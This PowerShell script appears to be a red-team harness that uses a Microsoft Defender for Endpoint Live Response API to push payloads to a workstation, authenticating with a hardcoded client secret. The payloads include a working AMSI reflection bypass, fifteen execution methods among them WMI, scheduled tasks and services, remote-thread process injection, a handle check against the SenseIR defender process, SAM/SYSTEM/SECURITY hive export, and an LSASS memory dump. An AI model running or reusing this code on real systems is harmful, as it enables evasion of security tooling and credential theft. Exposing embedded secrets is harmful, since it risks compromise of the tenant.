# ITER16B FIXUP — Re-run AMSI-blocked tests on ws2 (PPL=0x00, AMSI bypassable)
# Tests: S1A (15 exec methods), S2A (injection), S2B (cross-session), S4 (credentials)
# Strategy: Chain AMSI bypass (reflection) before each advanced payload
$ErrorActionPreference = 'Continue'

$tenantId  = 'a92a42cd-bf8c-46ba-aa4e-64cbc9e030d9'
$appId     = '38c8e1eb-13be-4d80-9310-728d782c1e37'
$secret    = 'wxi8Q~S6YWoJnvoEmeIKr4pyIcCHaQJTo3CdDcCD'
$baseUri   = 'https://api.securitycenter.microsoft.com'

# ws2 machine ID
$ws2Id = 'b0b5282ec14e5f05707d6c3154050610777bcbde'
$machineId = $ws2Id

Write-Host "=== ITER16B FIXUP ==="
Write-Host "START: $(Get-Date -Format 'yyyy-MM-dd HH:mm:ss')"
Write-Host "TARGET: ws2 ($ws2Id)"

# --- Auth ---
function Ensure-Token {
    $tokenBody = @{ grant_type='client_credentials'; client_id=$appId; client_secret=$secret; scope='https://api.securitycenter.microsoft.com/.default' }
    $script:token = (Invoke-RestMethod -Uri "https://login.microsoftonline.com/$tenantId/oauth2/v2.0/token" -Method POST -Body $tokenBody).access_token
    $script:headers = @{ Authorization = "Bearer $($script:token)"; 'Content-Type' = 'application/json' }
    Write-Host "TOKEN: $(Get-Date -Format 'HH:mm:ss')"
}

function Run-B64 {
    param([string]$testName, [string]$machineId, [string]$payloadPS, [string]$scriptName='st3_b64exec.ps1')
    Write-Host "[$testName] START on ws2 $(Get-Date -Format 'HH:mm:ss')"
    $b64 = [Convert]::ToBase64String([System.Text.Encoding]::Unicode.GetBytes($payloadPS))
    $body = @{
        Comment = "i16b_$testName"
        Commands = @(@{ type = 'RunScript'; params = @(@{key='ScriptName';value=$scriptName}; @{key='Args';value=$b64}) })
    } | ConvertTo-Json -Depth 5
    Ensure-Token
    try {
        $resp = Invoke-RestMethod -Uri "$baseUri/api/machines/$machineId/runliveresponse" -Method POST -Headers $script:headers -Body $body
        $actionId = $resp.id
        Write-Host "[$testName] ActionId=$actionId"
        # Poll for completion
        $maxPoll = 40; $poll = 0
        while ($poll -lt $maxPoll) {
            Start-Sleep 5
            $poll++
            try {
                $status = Invoke-RestMethod -Uri "$baseUri/api/machineactions/$actionId" -Headers $script:headers
                if ($status.status -in @('Succeeded','Failed','TimeOut','Cancelled')) {
                    Write-Host "[$testName] $($status.status) $(Get-Date -Format 'HH:mm:ss')"
                    if ($status.status -eq 'Succeeded') {
                        try {
                            $dl = Invoke-RestMethod -Uri "$baseUri/api/machineactions/$actionId/GetLiveResponseResultDownloadLink(index=0)" -Headers $script:headers
                            $raw = (Invoke-WebRequest -Uri $dl.value -UseBasicParsing).Content
                            if ($raw -is [byte[]]) { $raw = [System.Text.Encoding]::UTF8.GetString($raw) }
                            return $raw
                        } catch { Write-Host "[$testName] DL_ERR: $_"; return $null }
                    }
                    return $null
                }
            } catch {}
        }
        Write-Host "[$testName] TIMEOUT"
        return $null
    } catch {
        if ($_ -match 'ActiveRequestAlreadyExists') {
            Write-Host "[$testName] ACTIVE_SESSION - cancelling..."
            try {
                $actions = Invoke-RestMethod -Uri "$baseUri/api/machineactions?`$filter=machineId eq '$machineId' and status eq 'InProgress'" -Headers $script:headers
                foreach ($a in $actions.value) {
                    Invoke-RestMethod -Uri "$baseUri/api/machineactions/$($a.id)/cancel" -Method POST -Headers $script:headers -Body '{}' | Out-Null
                }
            } catch {}
            Start-Sleep 15
            return Run-B64 -testName $testName -machineId $machineId -payloadPS $payloadPS -scriptName $scriptName
        }
        Write-Host "[$testName] ERR: $_"
        return $null
    }
}

function Decode-Result($raw) {
    if (-not $raw) { return $null }
    try {
        $json = $raw | ConvertFrom-Json
        $out = $json.script_output -replace '\\n', "`n" -replace '\\u0000', '' -replace '\\\\', '\'
        $out = $out -replace 'Transcript started, output file is [^\n]+\n?', ''
        return $out.Trim()
    } catch {
        return $raw.Substring(0, [Math]::Min(500, $raw.Length))
    }
}

$results = @{}

Ensure-Token

# Cancel any active sessions on ws2
Write-Host "`n--- Cancelling active sessions on ws2 ---"
try {
    $actions = Invoke-RestMethod -Uri "$baseUri/api/machineactions?`$filter=machineId eq '$ws2Id' and status eq 'InProgress'" -Headers $script:headers
    foreach ($a in $actions.value) {
        Write-Host "  Cancelling $($a.id)..."
        Invoke-RestMethod -Uri "$baseUri/api/machineactions/$($a.id)/cancel" -Method POST -Headers $script:headers -Body '{}' | Out-Null
    }
    if ($actions.value.Count -gt 0) { Start-Sleep 10 }
} catch { Write-Host "  Cancel err: $_" }

# ===================================================================
# TEST 1: 15 EXECUTION METHODS (with AMSI bypass prefix)
# ===================================================================
Write-Host "`n========================================="
Write-Host "TEST 1: 15 EXEC METHODS + AMSI BYPASS [ws2]"
Write-Host "========================================="

$amsiBypass = @'
# AMSI Reflection bypass
try {
    $r=[Runtime.InteropServices.RuntimeEnvironment]
    $a=[Ref].Assembly.GetTypes() | Where-Object { $_.Name -like '*iUtils' }
    $f=$a.GetFields([Reflection.BindingFlags]'NonPublic,Static') | Where-Object { $_.Name -like '*Context' }
    if ($f) {
        $p=[IntPtr]::Zero
        $f.SetValue($null, $p)
        Write-Output "AMSI_BYPASS: Context zeroed"
    }
} catch { Write-Output "AMSI_BYPASS: ERR=$_" }
'@

$execPayload = $amsiBypass + @'

$ErrorActionPreference = 'Continue'
Write-Output "=== 15_EXEC_METHODS ==="
Write-Output "HOST=$(hostname) USER=$(whoami) PID=$PID LANG=$($ExecutionContext.SessionState.LanguageMode)"

# M1: Direct PS
Write-Output "M1_DIRECT: $(whoami) PID=$PID"

# M2: ScriptBlock::Create
$sb = [ScriptBlock]::Create('whoami /priv | Select-String Enabled | Measure-Object | Select-Object -Expand Count')
Write-Output "M2_SCRIPTBLOCK: priv_count=$(&$sb)"

# M3: IEX
Write-Output "M3_IEX: $(IEX 'Get-Process -Id $PID | Select-Object -Expand ProcessName')"

# M4: cmd.exe /c
$m4 = cmd.exe /c "echo M4_CMD_OK & hostname" 2>&1
Write-Output "M4_CMD: $($m4 -join ' | ')"

# M5: Nested PS
$m5 = powershell.exe -NoP -C "Write-Output 'M5_NESTED:OK PID=$PID HOST=$env:COMPUTERNAME'" 2>&1
Write-Output "M5_NESTED: $($m5 -join ' ')"

# M6: .NET Process::Start
try {
    $psi = New-Object Diagnostics.ProcessStartInfo
    $psi.FileName = 'cmd.exe'
    $psi.Arguments = '/c echo M6_DOTNET_OK'
    $psi.UseShellExecute = $false
    $psi.RedirectStandardOutput = $true
    $psi.CreateNoWindow = $true
    $p = [Diagnostics.Process]::Start($psi)
    $m6 = $p.StandardOutput.ReadToEnd()
    $p.WaitForExit()
    Write-Output "M6_PROCESS: $($m6.Trim())"
} catch { Write-Output "M6_ERR: $_" }

# M7: WMI Create
try {
    $outFile = "C:\ProgramData\Microsoft\Windows Defender Advanced Threat Protection\Temp\PSScriptOutputs\m7_wmi_$(Get-Random).txt"
    ([wmiclass]"Win32_Process").Create("cmd /c hostname > `"$outFile`"") | Out-Null
    Start-Sleep 2
    $m7 = Get-Content $outFile -EA SilentlyContinue
    Remove-Item $outFile -EA SilentlyContinue
    Write-Output "M7_WMI: $m7"
} catch { Write-Output "M7_ERR: $_" }

# M8: Start-Process
try {
    $outFile2 = "C:\ProgramData\Microsoft\Windows Defender Advanced Threat Protection\Temp\PSScriptOutputs\m8_sp_$(Get-Random).txt"
    Start-Process cmd.exe -ArgumentList "/c echo M8_STARTPROC_OK > `"$outFile2`"" -Wait -NoNewWindow
    Start-Sleep 1
    $m8 = Get-Content $outFile2 -EA SilentlyContinue
    Remove-Item $outFile2 -EA SilentlyContinue
    Write-Output "M8_STARTPROC: $($m8.Trim())"
} catch { Write-Output "M8_ERR: $_" }

# M9: EncodedCommand
$encCmd = [Convert]::ToBase64String([System.Text.Encoding]::Unicode.GetBytes('Write-Output "M9_ENCODED:OK"'))
$m9 = powershell.exe -NoP -EncodedCommand $encCmd 2>&1
Write-Output "M9_ENCODED: $($m9 -join ' ')"

# M10: Reflection Assembly
try {
    $code = @"
using System;
public class M10Test {
    public static string Run() {
        return "M10_REFLECT:PID=" + System.Diagnostics.Process.GetCurrentProcess().Id;
    }
}
"@
    Add-Type -TypeDefinition $code -Language CSharp
    Write-Output "M10_REFLECT: $([M10Test]::Run())"
} catch { Write-Output "M10_ERR: $_" }

# M11: File write + dot-source
try {
    $tmpScript = "C:\ProgramData\Microsoft\Windows Defender Advanced Threat Protection\Temp\PSScriptOutputs\m11_$(Get-Random).ps1"
    Set-Content -Path $tmpScript -Value 'Write-Output "M11_FILESRC:OK PID=$PID"'
    . $tmpScript
    Remove-Item $tmpScript -EA SilentlyContinue
} catch { Write-Output "M11_ERR: $_" }

# M12: Dot-source inline
. ([ScriptBlock]::Create('Write-Output "M12_DOTSRC_INLINE:OK"'))

# M13: WScript.Shell COM
try {
    $ws = New-Object -COM WScript.Shell
    $ex = $ws.Exec('cmd /c whoami')
    do { Start-Sleep -Milliseconds 100 } while ($ex.Status -eq 0)
    $m13 = $ex.StdOut.ReadAll()
    Write-Output "M13_WSCRIPT: $($m13.Trim())"
} catch { Write-Output "M13_ERR: $_" }

# M14: Scheduled Task
try {
    schtasks /create /tn i16btest /tr "cmd /c echo M14_SCHTASK_OK > C:\Temp\m14.txt" /sc once /st 00:00 /f 2>&1 | Out-Null
    schtasks /run /tn i16btest 2>&1 | Out-Null
    Start-Sleep 3
    $m14 = Get-Content "C:\Temp\m14.txt" -EA SilentlyContinue
    schtasks /delete /tn i16btest /f 2>&1 | Out-Null
    Remove-Item "C:\Temp\m14.txt" -EA SilentlyContinue
    Write-Output "M14_SCHTASK: $($m14.Trim())"
} catch { Write-Output "M14_ERR: $_" }

# M15: Service creation
try {
    $svcOut = "C:\Temp\m15_svc.txt"
    sc.exe create i16bsvc binPath= "cmd /c echo M15_SVC_OK > $svcOut" type= own start= demand 2>&1 | Out-Null
    sc.exe start i16bsvc 2>&1 | Out-Null
    Start-Sleep 2
    $m15 = Get-Content $svcOut -EA SilentlyContinue
    sc.exe delete i16bsvc 2>&1 | Out-Null
    Remove-Item $svcOut -EA SilentlyContinue
    Write-Output "M15_SERVICE: $m15"
} catch { Write-Output "M15_ERR: $_" }

Write-Output "*** 15_METHODS_COMPLETE ***"
'@

$raw = Run-B64 -testName "FIX_S1A" -machineId $ws2Id -payloadPS $execPayload
$decoded = Decode-Result $raw
$results['FIX_S1A'] = $decoded
Write-Host $decoded
Start-Sleep 15

# ===================================================================
# TEST 2: INJECTION CHAIN (with AMSI bypass prefix)
# ===================================================================
Write-Host "`n========================================="
Write-Host "TEST 2: INJECTION CHAIN + AMSI BYPASS [ws2]"
Write-Host "========================================="

$injectPayload = $amsiBypass + @'

$ErrorActionPreference = 'Continue'
Write-Output "=== INJECTION_CHAIN ==="

# Add-Type for P/Invoke
$sig = @"
using System;
using System.Runtime.InteropServices;
public class Inject16 {
    [DllImport("kernel32.dll")] public static extern IntPtr OpenProcess(uint a, bool b, int c);
    [DllImport("kernel32.dll")] public static extern IntPtr VirtualAllocEx(IntPtr h, IntPtr a, uint s, uint t, uint p);
    [DllImport("kernel32.dll")] public static extern bool WriteProcessMemory(IntPtr h, IntPtr b, byte[] buf, uint s, out IntPtr w);
    [DllImport("kernel32.dll")] public static extern bool ReadProcessMemory(IntPtr h, IntPtr b, byte[] buf, uint s, out IntPtr r);
    [DllImport("kernel32.dll")] public static extern IntPtr CreateRemoteThread(IntPtr h, IntPtr a, uint s, IntPtr sa, IntPtr p, uint f, out IntPtr t);
    [DllImport("kernel32.dll")] public static extern uint WaitForSingleObject(IntPtr h, uint ms);
    [DllImport("kernel32.dll")] public static extern bool VirtualFreeEx(IntPtr h, IntPtr a, uint s, uint t);
    [DllImport("kernel32.dll")] public static extern bool CloseHandle(IntPtr h);
}
"@
try {
    Add-Type -TypeDefinition $sig -Language CSharp
    Write-Output "ADD_TYPE: OK"
} catch { Write-Output "ADD_TYPE: ERR=$_"; exit }

# Find non-PPL target
$targets = @('svchost','RuntimeBroker','sihost','taskhostw','explorer')
$target = $null
foreach ($t in $targets) {
    $procs = Get-Process -Name $t -EA SilentlyContinue
    if ($procs) { $target = $procs[0]; break }
}
if (-not $target) { Write-Output "NO_TARGET"; exit }
Write-Output "TARGET: $($target.ProcessName) PID=$($target.Id)"

# Full CRT chain
$hProc = [Inject16]::OpenProcess(0x1F0FFF, $false, $target.Id)
Write-Output "OPEN: handle=$hProc"

$alloc = [Inject16]::VirtualAllocEx($hProc, [IntPtr]::Zero, 4096, 0x3000, 0x40)
Write-Output "ALLOC: addr=$alloc"

# NOP sled + RET
$shellcode = [byte[]]::new(64)
for ($i=0; $i -lt 63; $i++) { $shellcode[$i] = 0x90 }
$shellcode[63] = 0xC3

$written = [IntPtr]::Zero
$wOk = [Inject16]::WriteProcessMemory($hProc, $alloc, $shellcode, 64, [ref]$written)
Write-Output "WRITE: ok=$wOk bytes=$written"

# Verify
$readBuf = [byte[]]::new(64)
$readBytes = [IntPtr]::Zero
$rOk = [Inject16]::ReadProcessMemory($hProc, $alloc, $readBuf, 64, [ref]$readBytes)
$match = ($readBuf[0] -eq 0x90) -and ($readBuf[63] -eq 0xC3)
Write-Output "VERIFY: ok=$rOk bytes=$readBytes match=$match first=$($readBuf[0]) last=$($readBuf[63])"

# CRT
$threadId = [IntPtr]::Zero
$hThread = [Inject16]::CreateRemoteThread($hProc, [IntPtr]::Zero, 0, $alloc, [IntPtr]::Zero, 0, [ref]$threadId)
Write-Output "CRT: thread=$hThread threadId=$threadId"

$wait = [Inject16]::WaitForSingleObject($hThread, 5000)
Write-Output "WAIT: result=$wait (0=OK)"

# Cleanup
[Inject16]::VirtualFreeEx($hProc, $alloc, 0, 0x8000) | Out-Null
[Inject16]::CloseHandle($hThread) | Out-Null
[Inject16]::CloseHandle($hProc) | Out-Null
Write-Output "CLEANUP: done"

# SenseIR access test
Write-Output "`n--- SENSEIR_ACCESS ---"
$senseIR = Get-Process SenseIR -EA SilentlyContinue
if ($senseIR) {
    $hSense = [Inject16]::OpenProcess(0x0800, $false, $senseIR.Id)  # SUSPEND_RESUME
    Write-Output "SENSEIR: PID=$($senseIR.Id) SUSPEND_HANDLE=$hSense"
    $hTerminate = [Inject16]::OpenProcess(0x0001, $false, $senseIR.Id)  # TERMINATE
    Write-Output "SENSEIR: TERMINATE_HANDLE=$hTerminate"
    if ($hSense -ne [IntPtr]::Zero) { [Inject16]::CloseHandle($hSense) | Out-Null }
    if ($hTerminate -ne [IntPtr]::Zero) { [Inject16]::CloseHandle($hTerminate) | Out-Null }
}

Write-Output "*** INJECTION_COMPLETE ***"
'@

$raw = Run-B64 -testName "FIX_S2A" -machineId $ws2Id -payloadPS $injectPayload
$decoded = Decode-Result $raw
$results['FIX_S2A'] = $decoded
Write-Host $decoded
Start-Sleep 15

# ===================================================================
# TEST 3: CREDENTIAL EXTRACTION (with AMSI bypass prefix)
# ===================================================================
Write-Host "`n========================================="
Write-Host "TEST 3: CREDENTIALS + AMSI BYPASS [ws2]"
Write-Host "========================================="

$credPayload = $amsiBypass + @'

$ErrorActionPreference = 'Continue'
Write-Output "=== CREDENTIAL_EXTRACTION ==="

# SAM/SYSTEM/SECURITY hive export
$outDir = "C:\ProgramData\Microsoft\Windows Defender Advanced Threat Protection\Temp\PSScriptOutputs"
foreach ($hive in @('SAM','SYSTEM','SECURITY')) {
    $path = "$outDir\i16b_$hive"
    try {
        reg.exe save "HKLM\$hive" $path /y 2>&1 | Out-Null
        $fi = Get-Item $path -EA SilentlyContinue
        $bytes = [IO.File]::ReadAllBytes($path) | Select-Object -First 8
        $hex = ($bytes | ForEach-Object { '{0:X2}' -f $_ }) -join ' '
        Write-Output "${hive}: size=$($fi.Length) header=$hex"
        Remove-Item $path -EA SilentlyContinue
    } catch { Write-Output "${hive}: ERR=$_" }
}

# Boot key parts
Write-Output "`n--- BOOT_KEY ---"
foreach ($part in @('JD','Skew1','GBG','Data')) {
    try {
        $key = Get-ItemProperty "HKLM:\SYSTEM\CurrentControlSet\Control\Lsa\$part" -EA SilentlyContinue
        Write-Output "LSA_$part : $(if($key){'EXISTS'}else{'MISSING'})"
    } catch { Write-Output "LSA_$part : ERR" }
}

# LSASS info
Write-Output "`n--- LSASS ---"
$lsass = Get-Process lsass -EA SilentlyContinue
if ($lsass) {
    Write-Output "LSASS: PID=$($lsass.Id) WS=$([math]::Round($lsass.WorkingSet64/1MB))MB"

    # Add-Type for MiniDump
    $dumpSig = @"
using System;
using System.Runtime.InteropServices;
public class MiniDump16 {
    [DllImport("dbghelp.dll")] public static extern bool MiniDumpWriteDump(IntPtr h, uint pid, IntPtr file, uint type, IntPtr exParam, IntPtr userStream, IntPtr callback);
    [DllImport("kernel32.dll")] public static extern IntPtr OpenProcess(uint a, bool b, int c);
    [DllImport("kernel32.dll")] public static extern bool CloseHandle(IntPtr h);
}
"@
    try {
        Add-Type -TypeDefinition $dumpSig -Language CSharp
        $hLsass = [MiniDump16]::OpenProcess(0x1F0FFF, $false, $lsass.Id)
        Write-Output "LSASS_HANDLE: $hLsass"

        if ($hLsass -ne [IntPtr]::Zero) {
            # ReadProcessMemory first 4096 bytes
            $readSig = @"
using System;
using System.Runtime.InteropServices;
public class RPM16 {
    [DllImport("kernel32.dll")] public static extern bool ReadProcessMemory(IntPtr h, IntPtr b, byte[] buf, uint s, out IntPtr r);
}
"@
            Add-Type -TypeDefinition $readSig -Language CSharp
            $buf = [byte[]]::new(64)
            $read = [IntPtr]::Zero
            $rOk = [RPM16]::ReadProcessMemory($hLsass, $lsass.MainModule.BaseAddress, $buf, 64, [ref]$read)
            $hex = ($buf | Select-Object -First 16 | ForEach-Object { '{0:X2}' -f $_ }) -join ' '
            Write-Output "LSASS_READ: ok=$rOk bytes=$read header=$hex"

            # MiniDump
            $dumpPath = "$outDir\i16b_lsass.dmp"
            $fs = [IO.File]::Create($dumpPath)
            $startTime = Get-Date
            $ok = [MiniDump16]::MiniDumpWriteDump($hLsass, $lsass.Id, $fs.SafeFileHandle.DangerousGetHandle(), 2, [IntPtr]::Zero, [IntPtr]::Zero, [IntPtr]::Zero)
            $dur = (Get-Date) - $startTime
            $fs.Close()
            $dumpInfo = Get-Item $dumpPath -EA SilentlyContinue
            $dumpHeader = [IO.File]::ReadAllBytes($dumpPath) | Select-Object -First 4
            $magic = [System.Text.Encoding]::ASCII.GetString($dumpHeader)
            Write-Output "MINIDUMP: ok=$ok size=$([math]::Round($dumpInfo.Length/1MB,1))MB duration=$([math]::Round($dur.TotalSeconds,1))s magic=$magic"
            Remove-Item $dumpPath -EA SilentlyContinue

            [MiniDump16]::CloseHandle($hLsass) | Out-Null
        }
    } catch { Write-Output "LSASS_DUMP_ERR: $_" }
}

# LSA secrets count
Write-Output "`n--- LSA_SECRETS ---"
try {
    $secrets = Get-ChildItem 'HKLM:\SECURITY\Policy\Secrets' -EA SilentlyContinue
    Write-Output "SECRET_COUNT: $($secrets.Count)"
    foreach ($s in $secrets) {
        Write-Output "  SECRET: $($s.PSChildName)"
    }
} catch { Write-Output "SECRETS: ERR=$_" }

# Cached logons
try {
    $cached = Get-ItemProperty 'HKLM:\SECURITY\Cache' -EA SilentlyContinue
    $cacheCount = ($cached.PSObject.Properties | Where-Object { $_.Name -match '^NL\$' }).Count
    Write-Output "CACHED_LOGONS: $cacheCount"
} catch {}

Write-Output "*** CREDS_COMPLETE ***"
'@

$raw = Run-B64 -testName "FIX_S4" -machineId $ws2Id -payloadPS $credPayload
$decoded = Decode-Result $raw
$results['FIX_S4'] = $decoded
Write-Host $decoded
Start-Sleep 15

# ===================================================================
# TEST 4: ARGS DELIVERY ON ws2 (different wrapper than ws1)
# ===================================================================
Write-Host "`n========================================="
Write-Host "TEST 4: ARGS DELIVERY ON ws2"
Write-Host "========================================="

# Simple Args test
$body = @{
    Comment = "i16b_args_test"
    Commands = @(@{
        type = 'RunScript'
        params = @(
            @{key='ScriptName';value='st3_argsforbidden.ps1'}
            @{key='Args';value='Write-Output "ARGS_WS2: PID=$PID HOST=$(hostname) USER=$(whoami)"'}
        )
    })
} | ConvertTo-Json -Depth 5

Ensure-Token
Write-Host "[FIX_S1B] START on ws2 $(Get-Date -Format 'HH:mm:ss')"
try {
    $resp = Invoke-RestMethod -Uri "$baseUri/api/machines/$ws2Id/runliveresponse" -Method POST -Headers $script:headers -Body $body
    $actionId = $resp.id
    Write-Host "[FIX_S1B] ActionId=$actionId"
    $poll = 0
    while ($poll -lt 30) {
        Start-Sleep 5; $poll++
        try {
            $status = Invoke-RestMethod -Uri "$baseUri/api/machineactions/$actionId" -Headers $script:headers
            if ($status.status -in @('Succeeded','Failed','TimeOut','Cancelled')) {
                Write-Host "[FIX_S1B] $($status.status)"
                if ($status.status -eq 'Succeeded') {
                    $dl = Invoke-RestMethod -Uri "$baseUri/api/machineactions/$actionId/GetLiveResponseResultDownloadLink(index=0)" -Headers $script:headers
                    $raw = (Invoke-WebRequest -Uri $dl.value -UseBasicParsing).Content
                    if ($raw -is [byte[]]) { $raw = [System.Text.Encoding]::UTF8.GetString($raw) }
                    $decoded = Decode-Result $raw
                    $results['FIX_S1B'] = $decoded
                    Write-Host $decoded
                }
                break
            }
        } catch {}
    }
} catch { Write-Host "[FIX_S1B] ERR: $_" }

# ===================================================================
# SUMMARY
# ===================================================================
Write-Host "`n========================================="
Write-Host "=== ITER16B FIXUP RESULTS ==="
Write-Host "========================================="
$pass = 0; $fail = 0
foreach ($t in $results.Keys | Sort-Object) {
    $status = if ($results[$t] -match 'COMPLETE|M1_DIRECT|ARGS_WS2') { 'PASS'; $pass++ } else { 'FAIL'; $fail++ }
    Write-Host "  $t : $status"
}
Write-Host "TOTAL: $($results.Count) PASS: $pass FAIL: $fail"
Write-Host "END: $(Get-Date -Format 'yyyy-MM-dd HH:mm:ss')"

# Save results
$outFile = 'C:\Users\akefa\.claude\plans\iter16b_results.txt'
"=== ITER16B FIXUP RESULTS ===" | Out-File $outFile
"TIMESTAMP=$(Get-Date -Format 'yyyy-MM-dd HH:mm:ss')" | Out-File $outFile -Append
"TARGET=ws2" | Out-File $outFile -Append
foreach ($t in $results.Keys | Sort-Object) {
    "`n--- $t ---" | Out-File $outFile -Append
    $results[$t] | Out-File $outFile -Append
}
Write-Host "Results saved: $outFile"
